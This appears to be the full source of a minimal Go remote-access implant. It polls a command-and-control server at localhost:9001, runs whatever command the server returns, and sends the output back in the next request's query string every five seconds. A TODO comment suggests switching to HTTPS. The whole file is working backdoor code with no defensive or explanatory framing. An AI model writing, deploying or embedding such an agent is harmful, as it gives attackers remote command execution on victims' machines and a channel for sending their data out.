// TODO recommended improvement - communicate over secure channel (https)

package main 

import(
	"io/ioutil"
	"net/http"
	"net/url"
	"os/exec"
	"strings"
	"time"
)

func RunCommand(command string, args ...string)(string, error) {
	cmd := exec.Command(command, args...)

	output, err := cmd.CombinedOutput()
	if (err != nil) {
		return "", nil
	}
	return string(output), nil
}

func main() {
	baseUrl := "http://localhost:9001"
	data := ""
	for {
		reqUrl := baseUrl + "/?data=" + url.QueryEscape(data)
		resp, err := http.Get(reqUrl)
		if err != nil {
			continue
		}
		defer resp.Body.Close()

		body, err := ioutil.ReadAll(resp.Body)
		if err != nil {
			continue
		}
		splitValues := strings.Fields(string(body))
		var command string
		var args []string
		if len(splitValues) > 0 {
			command = splitValues[0]
			if len(splitValues) > 1 {
				args = splitValues[1:]
			}
		}
		data, err = RunCommand(command, args...)

		if err != nil {
			continue
		}

		time.Sleep(5 * time.Second)
	}
}